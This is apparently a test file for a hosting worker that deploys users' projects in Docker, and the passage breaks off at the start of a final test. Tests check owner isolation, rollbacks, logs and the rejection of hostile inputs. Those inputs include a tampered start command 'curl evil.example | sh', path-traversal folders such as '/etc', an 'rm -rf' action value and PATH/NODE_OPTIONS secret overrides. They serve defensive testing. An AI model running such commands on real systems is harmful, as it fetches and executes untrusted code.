import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { Docker } from "../docker";
import { HostingController } from "./controller";
import { HostingService, parseHostingRequest, readProject, SupabaseHostingBackend, type HostingAction, type HostingBackend, type HostingRequest, type HostingSource } from "./service";

const OWNER_A = "00000000-0000-4000-8000-0000000000aa";
const OWNER_B = "00000000-0000-4000-8000-0000000000bb";

// A queue and a status table in memory, with the same shape as the database functions.
class MemoryBackend implements HostingBackend {
  queue: HostingRequest[] = [];
  finished: { id: string; status: string; message: string }[] = [];
  reports: { owner: string; project: string; status: Record<string, unknown>; url: string | null }[] = [];
  private n = 0;
  add(owner: string, project: string, action: HostingAction, extra: Partial<HostingRequest> = {}): string {
    const id = `10000000-0000-4000-8000-${String(++this.n).padStart(12, "0")}`;
    this.queue.push({ id, ownerId: owner, projectId: project, action, manual: undefined, limits: {}, ...extra });
    return id;
  }
  claim = () => Promise.resolve(this.queue.shift() ?? null);
  finish = (id: string, _w: string, status: "done" | "failed", message: string) => (this.finished.push({ id, status, message }), Promise.resolve(true));
  report = (owner: string, project: string, status: Record<string, unknown>, url: string | null) => (this.reports.push({ owner, project, status, url }), Promise.resolve());
  logsPut: { kind: string; attempt: number; ok: boolean | null; lines: string[] }[] = [];
  putLog = (_w: string, _o: string, _p: string, kind: "build" | "runtime", attempt: number, ok: boolean | null, lines: string[]) => (this.logsPut.push({ kind, attempt, ok, lines }), Promise.resolve());
  last = () => this.finished.at(-1)!;
}

describe("the hosting worker's loop", () => {
  let tmp = "";
  let calls: string[][];
  let script: { buildCode: number; running: string; logs: string; listed: string };
  let backend: MemoryBackend;
  let pulled: { owner: string; project: string }[];
  let files: Record<string, Record<string, string>>;
  let now = 1_000;

  const res = (code: number, stdout = "", stderr = "") => Promise.resolve({ code, stdout, stderr });
  const docker: Docker = {
    run(args) {
      calls.push(args);
      const [c, sub] = args;
      if (c === "network" && sub === "inspect") return res(1);
      if (c === "run" && args.includes("--rm")) return res(script.buildCode, "built\n", script.buildCode ? "boom\n" : "");
      if (c === "inspect" && args.includes("{{.State.Running}} {{.State.ExitCode}}")) return res(0, `${script.running}\n`);
      if (c === "inspect") return res(0, "172.30.0.2\n");
      if (c === "logs") return res(0, script.logs);
      if (c === "ps") return res(0, script.listed);
      return res(0, "id\n");
    },
    start() {
      throw new Error("not used");
    },
  };
  const source: HostingSource = {
    pull(owner, project, into) {
      pulled.push({ owner, project });
      const f = files[`${owner}/${project}`];
      if (!f) return Promise.reject(new Error("no such project"));
      for (const [rel, text] of Object.entries(f)) {
        fs.mkdirSync(path.dirname(path.join(into, rel)), { recursive: true });
        fs.writeFileSync(path.join(into, rel), text);
      }
      return Promise.resolve();
    },
  };
  const NODE = { "package.json": JSON.stringify({ scripts: { start: "node server.js" } }), "server.js": "x" };
  // What a deploy of a project without criteria of its own says.
  const running = (version: number) => `Version ${version} is running. It has no criteria of its own, so only that it answers was checked.`;
  const controllerFor = (root = path.join(tmp, "hosting")) => new HostingController({ docker, root, user: "1000:1000", now: () => now, sleep: () => Promise.resolve(), healthAttempts: 2, probe: () => Promise.resolve(true), maxProjects: 3, check: () => Promise.resolve({ state: "basic", checks: [] }) });
  const serviceFor = (controller = controllerFor(), more: { stateFile?: string; backend?: HostingBackend } = {}) =>
    new HostingService({ controller, backend: more.backend ?? backend, source, worker: "w1", workdir: path.join(tmp, "work"), urlOf: (k) => `https://${k.replace(/_/g, "-")}.sites.test/`, ...more });

  beforeEach(() => {
    tmp = fs.mkdtempSync(path.join(os.tmpdir(), "orq-hservice-"));
    fs.mkdirSync(path.join(tmp, "work"));
    calls = [];
    script = { buildCode: 0, running: "true 0", logs: "", listed: "" };
    backend = new MemoryBackend();
    pulled = [];
    files = { [`${OWNER_A}/padel`]: NODE, [`${OWNER_B}/padel`]: NODE };
    now = 1_000;
  });
  afterEach(() => fs.rmSync(tmp, { recursive: true, force: true }));

  it("does nothing when nobody asked", async () => {
    expect(await serviceFor().runOnce()).toBe(false);
    expect(backend.finished).toEqual([]);
  });

  it("deploys a project from its own files, tells the app what it is now, and says done", async () => {
    const s = serviceFor();
    const id = backend.add(OWNER_A, "padel", "deploy");
    expect(await s.runOnce()).toBe(true);
    expect(pulled).toEqual([{ owner: OWNER_A, project: "padel" }]);
    expect(backend.last()).toMatchObject({ id, status: "done", message: running(1) });
    const key = s.keyOf(OWNER_A, "padel");
    expect(s.ownerOf(key)).toBe(OWNER_A);
    expect(backend.reports.at(-1)).toMatchObject({ owner: OWNER_A, project: "padel", url: `https://${key.replace(/_/g, "-")}.sites.test/` });
    expect(backend.reports.at(-1)!.status).toMatchObject({ state: "running", version: 1, lastError: null });
    // The app never learns the address inside the machine, and the copy of the files is gone.
    expect(JSON.stringify(backend.reports)).not.toContain("172.30");
    expect(fs.readdirSync(path.join(tmp, "work"))).toEqual([]);
  });

  it("keeps two people's projects with the same name apart", async () => {
    const s = serviceFor();
    backend.add(OWNER_A, "padel", "deploy");
    backend.add(OWNER_B, "padel", "deploy");
    await s.runOnce();
    await s.runOnce();
    expect(s.keyOf(OWNER_A, "padel")).not.toBe(s.keyOf(OWNER_B, "padel"));
    expect(s.ownerOf(s.keyOf(OWNER_B, "padel"))).toBe(OWNER_B);
    expect(s.ownerOf("nobody_000000000000")).toBeNull();
    expect(backend.finished.map((f) => f.status)).toEqual(["done", "done"]);
    expect(backend.reports.map((r) => r.owner)).toEqual([OWNER_A, OWNER_B]);
  });

  it("lets what was set by hand win over the project's own config, which wins over the guess", async () => {
    files[`${OWNER_A}/padel`] = { ...NODE, "own.js": "x", "request.js": "x", "orqestra.json": JSON.stringify({ start: "node own.js", port: 4100 }) };
    const s = serviceFor();
    backend.add(OWNER_A, "padel", "deploy");
    await s.runOnce();
    expect(calls.find((a) => a[0] === "run" && !a.includes("--rm"))!.slice(-3)).toEqual(["node:22-bookworm", "node", "own.js"]);
    backend.add(OWNER_A, "padel", "deploy", { manual: { start: "node request.js", port: 4200 } });
    await s.runOnce();
    const serves = calls.filter((a) => a[0] === "run" && !a.includes("--rm"));
    expect(serves.at(-1)!.slice(-2)).toEqual(["node", "request.js"]);
    expect(serves.at(-1)).toContain("PORT=4200");
  });

  it("passes a person's acceptance of removed checks on, without letting it replace the project's own settings", async () => {
    files[`${OWNER_A}/padel`] = { ...NODE, "own.js": "x", "orqestra.json": JSON.stringify({ start: "node own.js" }) };
    const controller = controllerFor();
    const deploy = vi.spyOn(controller, "deploy");
    const s = serviceFor(controller);
    backend.add(OWNER_A, "padel", "deploy", { manual: { acceptChecks: 3 } });
    await s.runOnce();
    expect(calls.find((a) => a[0] === "run" && !a.includes("--rm"))!.slice(-2)).toEqual(["node", "own.js"]);
    expect(deploy.mock.calls[0]![4]).toEqual({ acceptChecks: 3 });
  });

  describe("an app in a folder of its own", () => {
    const start = () => calls.find((a) => a[0] === "run" && !a.includes("--rm"));
    const onServer = (s: HostingService) => fs.readdirSync(path.join(tmp, "hosting", s.keyOf(OWNER_A, "club"), "v1")).filter((n) => n !== ".orq-public").sort();
    const deploy = async (manual?: unknown) => {
      const s = serviceFor();
      backend.add(OWNER_A, "club", "deploy", { manual });
      await s.runOnce();
      return s;
    };

    it("is what runs when the request names the folder, and nothing else of the project goes to the server", async () => {
      files[`${OWNER_A}/club`] = { "index.html": "home", "notes/plan.md": "x", "padel/package.json": NODE["package.json"], "padel/server.js": "x" };
      const s = await deploy({ root: "padel" });
      expect(backend.last()).toMatchObject({ status: "done", message: running(1) });
      expect(start()!.slice(-3)).toEqual(["npm", "run", "start"]);
      expect(onServer(s)).toEqual(["package.json", "server.js"]);
    });

    it("can be a page beside an app, which is then served and the app not started", async () => {
      files[`${OWNER_A}/club`] = { ...NODE, "site/index.html": "home" };
      const s = await deploy({ root: "site" });
      expect(backend.last().status).toBe("done");
      expect(start()).toBeUndefined();
      expect(onServer(s)).toEqual(["index.html"]);
    });

    it("takes its other settings from the request, else from its own config; the project's config can name the folder too", async () => {
      files[`${OWNER_A}/club`] = { "orqestra.json": JSON.stringify({ root: "padel" }), "padel/package.json": NODE["package.json"], "padel/server.js": "x", "padel/own.js": "x", "padel/request.js": "x", "padel/orqestra.json": JSON.stringify({ start: "node own.js" }) };
      await deploy();
      expect(start()!.slice(-2)).toEqual(["node", "own.js"]);
      calls = [];
      await deploy({ root: "padel", start: "node request.js" });
      expect(start()!.slice(-2)).toEqual(["node", "request.js"]);
    });

    it("is refused when there is no such folder, instead of putting something else on the server", async () => {
      files[`${OWNER_A}/club`] = { ...NODE };
      for (const root of ["gone", "server.js", "../club", "/etc", "a/../..", "", 5, null]) {
        await deploy({ root });
        expect(backend.last(), String(root)).toMatchObject({ status: "failed", message: "The app's folder is not among the project's files." });
      }
      expect(start()).toBeUndefined();
    });
  });

  it("says the real cause when the files cannot be copied, keeps it in the build log, and shows no paths", async () => {
    const pull = source.pull;
    const s = serviceFor();
    try {
      const failures: [Error, string][] = [
        [new Error("Storage read failed (500)."), "Storage read failed (500)."],
        [Object.assign(new Error("ENOSPC: no space left on device, write '/var/lib/orqestra/hosting-tmp/src-1/a'"), { code: "ENOSPC" }), "the hosting server's disk is full."],
        [new TypeError("fetch failed"), "the file storage could not be reached."],
      ];
      for (const [error, why] of failures) {
        source.pull = () => Promise.reject(error);
        backend.add(OWNER_A, "padel", "deploy");
        await s.runOnce();
        const message = `The project's files could not be copied, so nothing was deployed: ${why}`;
        expect(backend.last()).toMatchObject({ status: "failed", message });
        expect(backend.logsPut.at(-1)).toMatchObject({ kind: "build", ok: false, lines: [message] });
        expect(JSON.stringify([backend.reports, backend.logsPut])).not.toContain("/var/lib");
      }
      expect(new Set(backend.logsPut.map((l) => l.attempt)).size).toBe(3);
    } finally {
      source.pull = pull;
    }
  });

  it("says why when something is refused or fails, without internals, and keeps working", async () => {
    const s = serviceFor();
    backend.add(OWNER_A, "gone", "deploy");
    await s.runOnce();
    expect(backend.last()).toMatchObject({ status: "failed", message: "Something went wrong on the hosting worker. Try again." });
    script.buildCode = 1;
    backend.add(OWNER_A, "padel", "deploy");
    await s.runOnce();
    expect(backend.last()).toMatchObject({ status: "failed" });
    expect(backend.last().message).toMatch(/failed \(exit 1\)/);
    backend.add(OWNER_A, "padel", "rollback");
    await s.runOnce();
    expect(backend.last().message).toMatch(/no earlier version/);
    backend.add(OWNER_A, "padel", "start");
    await s.runOnce();
    expect(backend.last().message).toMatch(/nothing to start/);
    // A failed project is reported as failed, and a later deploy works.
    expect(backend.reports.at(-1)!.status).toMatchObject({ state: "failed" });
    script.buildCode = 0;
    backend.add(OWNER_A, "padel", "deploy");
    await s.runOnce();
    expect(backend.last().status).toBe("done");
  });

  it("stops, starts, restarts and rolls back on request", async () => {
    const s = serviceFor();
    for (const a of ["deploy", "deploy", "stop", "start", "restart", "rollback"] as const) {
      backend.add(OWNER_A, "padel", a);
      await s.runOnce();
      expect(backend.last().status, a).toBe("done");
    }
    expect(backend.finished.map((f) => f.message)).toEqual([running(1), running(2), "Stopped.", "Started.", "Restarted.", "Back to version 1."]);
    expect(backend.reports.at(-1)!.status).toMatchObject({ state: "running", version: 1 });
  });

  it("reports what changed on its own (a crash), and only then", async () => {
    const s = serviceFor();
    backend.add(OWNER_A, "padel", "deploy");
    await s.runOnce();
    const before = backend.reports.length;
    await s.sync();
    expect(backend.reports.length).toBe(before);
    script.running = "false 1";
    await s["o"].controller.tick();
    await s.sync();
    expect(backend.reports.length).toBe(before + 1);
    expect(backend.reports.at(-1)).toMatchObject({ url: null });
    expect(backend.reports.at(-1)!.status).toMatchObject({ state: "starting" });
    await s.sync();
    expect(backend.reports.length).toBe(before + 1);
  });

  it("takes its state back after a restart, and removes only containers it does not know", async () => {
    const stateFile = path.join(tmp, "state.json");
    const s1 = serviceFor(controllerFor(), { stateFile });
    backend.add(OWNER_A, "padel", "deploy");
    await s1.runOnce();
    // Windows has no owner-only file modes: it reports 0o666, so the check is for the systems the worker runs on.
    if (process.platform !== "win32") expect(fs.statSync(stateFile).mode & 0o077).toBe(0);
    const key = s1.keyOf(OWNER_A, "padel");
    // A new worker process: nothing in memory but the file.
    const c2 = controllerFor();
    const s2 = serviceFor(c2, { stateFile });
    script.listed = `orq-host-${key}-v1\norq-host-ghost-v9\n`;
    calls = [];
    expect(await s2.resume()).toEqual({ restored: 1, removed: 1 });
    expect(calls.filter((a) => a[0] === "rm").map((a) => a.at(-1))).toEqual(["orq-host-ghost-v9"]);
    expect(c2.status(key)).toMatchObject({ state: "running", versions: [1], current: { version: 1 } });
    expect(s2.ownerOf(key)).toBe(OWNER_A);
    // It can go on from there: a new deploy is version 2.
    backend.add(OWNER_A, "padel", "deploy");
    await s2.runOnce();
    expect(backend.last().message).toBe(running(2));
  });

  describe("a deleted project", () => {
    const PURGE = "20000000-0000-4000-8000-000000000001";
    const purges = (list: { owner: string; project: string }[]) => {
      const done: { ok: boolean; error: string | null }[] = [];
      const queue = list.map((p) => ({ id: PURGE, ownerId: p.owner, projectId: p.project }));
      Object.assign(backend, { claimPurge: () => Promise.resolve(queue.shift() ?? null), finishPurge: (_id: string, _w: string, ok: boolean, error: string | null) => (done.push({ ok, error }), Promise.resolve(true)) });
      return done;
    };

    it("is taken off the machine and forgotten, in the saved state too, and the project beside it is not", async () => {
      const stateFile = path.join(tmp, "state.json");
      const c = controllerFor();
      const s = serviceFor(c, { stateFile });
      backend.add(OWNER_A, "padel", "deploy");
      backend.add(OWNER_B, "padel", "deploy");
      await s.runOnce();
      await s.runOnce();
      const a = s.keyOf(OWNER_A, "padel");
      const b = s.keyOf(OWNER_B, "padel");
      const done = purges([{ owner: OWNER_A, project: "padel" }]);
      expect(await s.purgeOnce()).toBe(true);
      expect(await s.purgeOnce()).toBe(false);
      expect(done).toEqual([{ ok: true, error: null }]);
      expect(fs.readdirSync(path.join(tmp, "hosting"))).toEqual([b]);
      expect(s.ownerOf(a)).toBeNull();
      expect(s.statuses().map((x) => x.project)).toEqual([b]);
      expect(fs.readFileSync(stateFile, "utf8")).not.toContain(OWNER_A);
      // Nothing more is said about it.
      backend.reports.length = 0;
      await s.sync();
      expect(backend.reports.filter((r) => r.owner === OWNER_A)).toEqual([]);
    });

    it("does not start when it was deleted while its files were being copied", async () => {
      let go!: () => void;
      const gate = new Promise<void>((r) => (go = r));
      const slow: HostingSource = { pull: async (o, p, into, q) => (await gate, source.pull(o, p, into, q)) };
      const s = new HostingService({ controller: controllerFor(), backend, source: slow, worker: "w1", workdir: path.join(tmp, "work"), urlOf: () => null });
      backend.add(OWNER_A, "padel", "deploy");
      const deploying = s.runOnce();
      const done = purges([{ owner: OWNER_A, project: "padel" }]);
      const purging = s.purgeOnce();
      await new Promise((r) => setTimeout(r, 20));
      expect(done).toEqual([]);
      go();
      await Promise.all([deploying, purging]);
      expect(backend.last()).toMatchObject({ status: "failed", message: "The project was deleted." });
      expect(done).toEqual([{ ok: true, error: null }]);
      expect(calls.some((x) => x[0] === "run")).toBe(false);
      expect(s.statuses()).toEqual([]);
      expect(fs.readdirSync(path.join(tmp, "work"))).toEqual([]);
    });

    it("is not reported gone when Docker does not answer, and is tried again", async () => {
      const c = controllerFor();
      const s = serviceFor(c);
      backend.add(OWNER_A, "padel", "deploy");
      await s.runOnce();
      const done = purges([{ owner: OWNER_A, project: "padel" }, { owner: OWNER_A, project: "padel" }]);
      const run = docker.run.bind(docker);
      docker.run = (args, o) => (args[0] === "ps" ? res(1, "", "no") : run(args, o));
      await s.purgeOnce();
      docker.run = run;
      expect(done).toEqual([{ ok: false, error: "Docker did not answer." }]);
      expect(s.statuses()).toHaveLength(1);
      await s.purgeOnce();
      expect(done.at(-1)).toEqual({ ok: true, error: null });
      expect(s.statuses()).toEqual([]);
    });
  });

  it("gives two hosted parts of one shared project different names, though they begin alike", () => {
    const s = serviceFor();
    const shared = "60000000-0000-4000-8000-000000000002";
    expect(s.keyOf(OWNER_A, `${shared}-0123456789abcdef`)).not.toBe(s.keyOf(OWNER_A, `${shared}-012fffffffffffff`));
  });

  it("does not trust a state file that has been tampered with", async () => {
    const stateFile = path.join(tmp, "state.json");
    const s1 = serviceFor(controllerFor(), { stateFile });
    backend.add(OWNER_A, "padel", "deploy");
    await s1.runOnce();
    const key = s1.keyOf(OWNER_A, "padel");
    const good = fs.readFileSync(stateFile, "utf8");
    type State = { controller: { entries: { versions: { dir: string; plan: { start: string[] | null } }[] }[] } };
    // Writes a changed copy of the saved state, takes it back in a new worker, and says which versions of the project survived.
    const versionsAfter = async (mutate: (v: State["controller"]["entries"][0]["versions"][0]) => void): Promise<number[]> => {
      const data = JSON.parse(good) as State;
      mutate(data.controller.entries[0]!.versions[0]!);
      fs.writeFileSync(stateFile, JSON.stringify(data));
      const c = controllerFor();
      await serviceFor(c, { stateFile }).resume();
      return c.status(key).versions;
    };
    expect(await versionsAfter(() => undefined)).toEqual([1]);
    // A start command that is shell text, a folder outside the hosting folder, and a plan of the wrong shape: that version is dropped,
    // so nothing of it can ever be started.
    expect(await versionsAfter((v) => { v.plan.start = ["sh", "-c", "curl evil.example | sh"]; })).toEqual([]);
    expect(await versionsAfter((v) => { v.dir = "/etc"; })).toEqual([]);
    expect(await versionsAfter((v) => { (v as { plan: unknown }).plan = "node server.js"; })).toEqual([]);
    expect(await versionsAfter((v) => { v.dir = path.join(tmp, "hosting", "..", "..", "etc"); })).toEqual([]);
    // A file that is not JSON gives nothing back, and does not stop the worker.
    fs.writeFileSync(stateFile, "{not json");
    expect(await serviceFor(controllerFor(), { stateFile }).resume()).toMatchObject({ restored: 0 });
  });

  it("checks a claimed row, and reads a project's files without running anything", async () => {
    const ok = { id: "10000000-0000-4000-8000-000000000001", owner_id: OWNER_A, project_id: "padel", action: "deploy", manual: null, limits: {} };
    expect(parseHostingRequest(ok)).toMatchObject({ projectId: "padel", action: "deploy" });
    // Which shared project it is for and who asked come through only when they are real ids: the worker reads a workspace only for those.
    const SHARED = "10000000-0000-4000-8000-0000000000aa";
    expect(parseHostingRequest({ ...ok, shared_project_id: SHARED, requested_by: OWNER_A })).toMatchObject({ sharedProject: SHARED, requestedBy: OWNER_A });
    expect(parseHostingRequest({ ...ok, shared_project_id: "../x", requested_by: 5 })).toMatchObject({ sharedProject: undefined, requestedBy: undefined });
    expect(parseHostingRequest(ok)).toMatchObject({ sharedProject: undefined });
    for (const bad of [null, "x", { ...ok, id: "nope" }, { ...ok, owner_id: "x" }, { ...ok, project_id: "../x" }, { ...ok, action: "rm -rf" }]) expect(parseHostingRequest(bad)).toBeNull();
    const dir = path.join(tmp, "proj");
    fs.mkdirSync(path.join(dir, "node_modules/x"), { recursive: true });
    fs.mkdirSync(path.join(dir, "src"));
    fs.writeFileSync(path.join(dir, "package.json"), "{ not json");
    fs.writeFileSync(path.join(dir, "src/a.js"), "x");
    fs.writeFileSync(path.join(dir, "node_modules/x/i.js"), "x");
    fs.symlinkSync("/etc", path.join(dir, "link"));
    expect(readProject(dir)).toMatchObject({ files: expect.arrayContaining(["package.json", "src/a.js"]) as string[], packageJson: null, manual: undefined });
    expect(readProject(dir).files).not.toContain("node_modules/x/i.js");
    expect(readProject(dir).files).not.toContain("link");
  });

  it("calls the database functions with the worker's own sign-in", async () => {
    const seen: { url: string; body: unknown; auth: string | null }[] = [];
    const b = new SupabaseHostingBackend({
      url: "https://db.test/", apiKey: "pub", workerToken: "tok",
      fetch: ((url: string, init: { body: string; headers: Record<string, string> }) => {
        seen.push({ url, body: JSON.parse(init.body), auth: init.headers.authorization ?? null });
        const fn = url.split("/").pop();
        const body = fn === "hosting_claim" ? { id: "10000000-0000-4000-8000-000000000001", owner_id: OWNER_A, project_id: "padel", action: "stop", manual: null, limits: {} } : fn === "hosting_finish" ? true : null;
        return Promise.resolve({ ok: true, status: 200, text: () => Promise.resolve(body === null ? "" : JSON.stringify(body)) });
      }) as never,
    });
    expect(await b.claim("w1", 60)).toMatchObject({ action: "stop", ownerId: OWNER_A });
    expect(await b.finish("r", "w1", "done", "ok")).toBe(true);
    await b.report(OWNER_A, "padel", { state: "running" }, "https://x.test/");
    expect(seen.map((s) => s.url)).toEqual(["https://db.test/rest/v1/rpc/hosting_claim", "https://db.test/rest/v1/rpc/hosting_finish", "https://db.test/rest/v1/rpc/hosting_report"]);
    expect(seen[0]).toMatchObject({ body: { p_worker: "w1", p_lease_seconds: 60 }, auth: "Bearer tok" });
    expect(seen[2]!.body).toEqual({ p_owner: OWNER_A, p_project: "padel", p_status: { state: "running" }, p_url: "https://x.test/" });
  });

  it("reads a project's secrets for a project it has served, drops anything that is not a plain name with a text value, and answers none for a key it does not know", async () => {
    const answer: unknown = { runtime: { OK_KEY: "value-1234", lower: "x", PATH: "/evil", NODE_OPTIONS: "--x", EMPTY: "", NUM: 5, BIG: "x".repeat(8193), "A-B": "y" } };
    const calls: string[] = [];
    const backend = new SupabaseHostingBackend({
      url: "https://db.test/", apiKey: "pub", workerToken: "tok",
      fetch: ((url: string, init: { body: string }) => {
        calls.push(`${url.split("/").pop()} ${init.body}`);
        return Promise.resolve({ ok: true, status: 200, text: () => Promise.resolve(JSON.stringify(answer)) });
      }) as never,
    });
    expect(await backend.secrets("w1", OWNER_A, "padel")).toEqual({ OK_KEY: "value-1234" });
    expect(calls).toEqual([`hosting_secrets_for_project ${JSON.stringify({ p_worker: "w1", p_owner: OWNER_A, p_project: "padel" })}`]);
    const service = serviceFor(controllerFor(), { backend });
    const key = service.keyOf(OWNER_A, "padel");
    expect(await service.secretsFor(key)).toEqual({ OK_KEY: "value-1234" });
    expect(await service.secretsFor("nobody_000000000000")).toBeNull();
  });

  it("saves each build's log under its own attempt, and the running application's last lines apart from it, and not again when nothing changed", async () => {
    const s = serviceFor();
    backend.add(OWNER_A, "padel", "deploy");
    script.logs = "listening on 3000\nGET / 200\n";
    await s.runOnce();
    const build1 = backend.logsPut.filter((l) => l.kind === "build");
    const runtime = backend.logsPut.filter((l) => l.kind === "runtime");
    expect(build1).toHaveLength(1);
    expect(build1[0]).toMatchObject({ attempt: 1, ok: true });
    expect(build1[0]!.lines.join("\n")).toMatch(/built/);
    expect(runtime).toHaveLength(1);
    expect(runtime[0]).toMatchObject({ attempt: 0, ok: null, lines: ["listening on 3000", "GET / 200"] });
    // Nothing changed: nothing is saved again, however often it looks.
    await s.sync();
    await s.sync();
    expect(backend.logsPut).toHaveLength(2);
    // A build that fails is the next attempt, with its own log, and the running version's runtime stays as it was.
    script.buildCode = 1;
    backend.add(OWNER_A, "padel", "deploy");
    await s.runOnce();
    const failed = backend.logsPut.filter((l) => l.kind === "build").at(-1)!;
    expect(failed).toMatchObject({ attempt: 2, ok: false });
    expect(failed.lines.join("\n")).toMatch(/boom|failed/);
    expect(backend.logsPut.filter((l) => l.kind === "build")).toHaveLength(2);
  });

  it("reports why a deploy failed and which workspace version it was, in a status the database accepts", async () => {
    const withHead: HostingSource = { pull: (o, p, into, r) => source.pull(o, p, into, r).then(() => "Files from workspace version 77 (2 files, 1 KB, checked).") };
    const controller = new HostingController({ docker, root: path.join(tmp, "hosting"), user: "1000:1000", now: () => now, sleep: () => Promise.resolve(), healthAttempts: 2, probe: () => Promise.resolve(false) });
    script.running = "false 1";
    script.logs = `${`${"x".repeat(390)}\n`.repeat(150)}Error [ERR_MODULE_NOT_FOUND]: Cannot find module '/app/match.js' imported from /app/server.js`;
    const s = new HostingService({ controller, backend, source: withHead, worker: "w1", workdir: path.join(tmp, "work"), urlOf: () => "https://x.test/" });
    backend.add(OWNER_A, "padel", "deploy");
    await s.runOnce();
    const status = backend.reports.at(-1)!.status;
    expect(status).toMatchObject({ state: "failed", failure: { kind: "missing_file", file: "match.js", attempt: 1, revision: 77 } });
    // The database refuses a status over 20,000 bytes (hosting_report), and then the app would hear nothing at all.
    expect(Buffer.byteLength(JSON.stringify(status))).toBeLessThan(16_000);
    expect(backend.last().message).toMatch(/^Missing required module: match\.js, imported by server\.js\./);
    expect(backend.logsPut.find((l) => l.kind === "build" && l.attempt === 1)!.lines.at(-1)).toContain("Cannot find module");
  });

  it("tells the app what the checks found, for which workspace version, within the database's size limit", async () => {
    const withHead: HostingSource = { pull: (o, p, into, r) => source.pull(o, p, into, r).then(() => "Files from workspace version 77 (2 files, 1 KB, checked).") };
    let status: "passed" | "failed" = "passed";
    const many = () => Array.from({ length: 15 }, (_, i) => ({ id: `check-${i}`, title: "t".repeat(200), required: true, status, detail: "d".repeat(400) }));
    const controller = new HostingController({ docker, root: path.join(tmp, "hosting"), user: "1000:1000", now: () => now, sleep: () => Promise.resolve(), healthAttempts: 2, probe: () => Promise.resolve(true), check: () => Promise.resolve({ state: status, checks: many() }) });
    const s = new HostingService({ controller, backend, source: withHead, worker: "w1", workdir: path.join(tmp, "work"), urlOf: () => "https://x.test/" });
    backend.add(OWNER_A, "padel", "deploy");
    await s.runOnce();
    expect(backend.last()).toMatchObject({ status: "done" });
    expect(backend.last().message).toContain("Version 1 is running. Its checks passed (15).");
    expect(backend.reports.at(-1)!.status).toMatchObject({ verification: { attempt: 1, state: "passed", revision: 77 } });
    status = "failed";
    script.logs = `${"x".repeat(390)}\n`.repeat(150);
    backend.add(OWNER_A, "padel", "deploy");
    await s.runOnce();
    expect(backend.last()).toMatchObject({ status: "failed" });
    expect(backend.last().message).toMatch(/^Version 2 failed its checks, so version 1 keeps running\./);
    const told = backend.reports.at(-1)!.status;
    expect(told).toMatchObject({ state: "running", version: 1, workspaceVersion: 77, verification: { attempt: 2, state: "failed", revision: 77 }, failure: { kind: "checks", revision: 77 } });
    expect((told.verification as { checks: unknown[] }).checks).toHaveLength(15);
    expect(Buffer.byteLength(JSON.stringify(told))).toBeLessThan(16_000);
  });

  it("calls a rollback to a version that failed its checks done, and says that it failed them", async () => {
    let status: "passed" | "failed" = "failed";
    const controller = new HostingController({ docker, root: path.join(tmp, "hosting"), user: "1000:1000", now: () => now, sleep: () => Promise.resolve(), healthAttempts: 2, probe: () => Promise.resolve(true), check: () => Promise.resolve({ state: status, checks: [{ id: "join", title: "Join", required: true, status, detail: "nobody met" }] }) });
    const s = serviceFor(controller);
    backend.add(OWNER_A, "padel", "deploy");
    await s.runOnce();
    status = "passed";
    backend.add(OWNER_A, "padel", "deploy");
    await s.runOnce();
    backend.add(OWNER_A, "padel", "rollback");
    await s.runOnce();
    const warning = "Version 1 is running, but it failed its checks. Join: nobody met";
    expect(backend.last()).toMatchObject({ status: "done", message: `Back to version 1. ${warning}` });
    expect(backend.reports.at(-1)!.status).toMatchObject({ state: "running", version: 1, lastError: warning });
  });

  it("says so when a project has no criteria of its own, or something still has to be checked", async () => {
    let state: "basic" | "waiting" = "basic";
    const controller = new HostingController({ docker, root: path.join(tmp, "hosting"), user: "1000:1000", now: () => now, sleep: () => Promise.resolve(), healthAttempts: 2, probe: () => Promise.resolve(true), check: () => Promise.resolve({ state, checks: [] }) });
    const s = serviceFor(controller);
    backend.add(OWNER_A, "padel", "deploy");
    await s.runOnce();
    expect(backend.last().message).toBe(running(1));
    state = "waiting";
    backend.add(OWNER_A, "padel", "deploy");
    await s.runOnce();
    expect(backend.last().message).toBe("Version 2 is running. Something is still to be checked before it counts as verified.");
  });

  it("does not let a log that cannot be saved fail the deploy", async () => {
    const failing = new MemoryBackend();
    failing.putLog = () => Promise.reject(new Error("db down"));
    const errors: string[] = [];
    const s = new HostingService({ controller: controllerFor(), backend: failing, source, worker: "w1", workdir: path.join(tmp, "work"), urlOf: (k) => `https://${k}.sites.test/`, onError: (w) => errors.push(w) });
    failing.add(OWNER_A, "padel", "deploy");
    expect(await s.runOnce()).toBe(true);
    expect(failing.last()).toMatchObject({ status: "done" });
    expect(errors.some((e) => e.startsWith("logs "))).toBe(true);
  });

  it("says which workspace version the running version was built from, keeps it through a restart and a rollback, and says nothing for a project not built from a workspace", async () => {
    let head = 41;
    const withHead: HostingSource = { pull: (o, p, into, r) => source.pull(o, p, into, r).then(() => `Files from workspace version ${head} (2 files, 1 KB, checked).`) };
    const stateFile = path.join(tmp, "state.json");
    const mk = (src: HostingSource, c = controllerFor()) => new HostingService({ controller: c, backend, source: src, worker: "w1", workdir: path.join(tmp, "work"), urlOf: () => "https://x.test/", stateFile });
    const s1 = mk(withHead);
    backend.add(OWNER_A, "padel", "deploy");
    await s1.runOnce();
    expect(backend.reports.at(-1)!.status).toMatchObject({ version: 1, workspaceVersion: 41 });
    head = 55;
    backend.add(OWNER_A, "padel", "deploy");
    await s1.runOnce();
    expect(backend.reports.at(-1)!.status).toMatchObject({ version: 2, workspaceVersion: 55 });
    // Back to version 1: it was built from workspace version 41, not 55.
    backend.add(OWNER_A, "padel", "rollback");
    await s1.runOnce();
    expect(backend.reports.at(-1)!.status).toMatchObject({ version: 1, workspaceVersion: 41 });
    // A new worker process knows it too.
    const s2 = mk(withHead, controllerFor());
    await s2.resume();
    await (s2 as unknown as { report(k: string, f: boolean): Promise<void> }).report(s2.keyOf(OWNER_A, "padel"), true);
    expect(backend.reports.at(-1)!.status).toMatchObject({ version: 1, workspaceVersion: 41 });
    // A project built from its own cloud copy (no workspace) says null, and a line that merely looks like it does not count.
    backend.add(OWNER_B, "padel", "deploy");
    await mk(source).runOnce();
    expect(backend.reports.at(-1)!.status).toMatchObject({ workspaceVersion: null });
    const odd = mk({ pull: (o, p, into, r) => source.pull(o, p, into, r).then(() => "Notes: Files from workspace version 9 (x)") });
    backend.add(OWNER_B, "padel", "deploy");
    await odd.runOnce();
    expect(backend.reports.at(-1)!.status).toMatchObject({ workspaceVersion: null });
  });

  it("knows a project by its own id for each of its own names, also after a restart, and knows nothing of a name it did not make", async () => {
    const stateFile = path.join(tmp, "state.json");
    const s1 = serviceFor(controllerFor(), { stateFile });
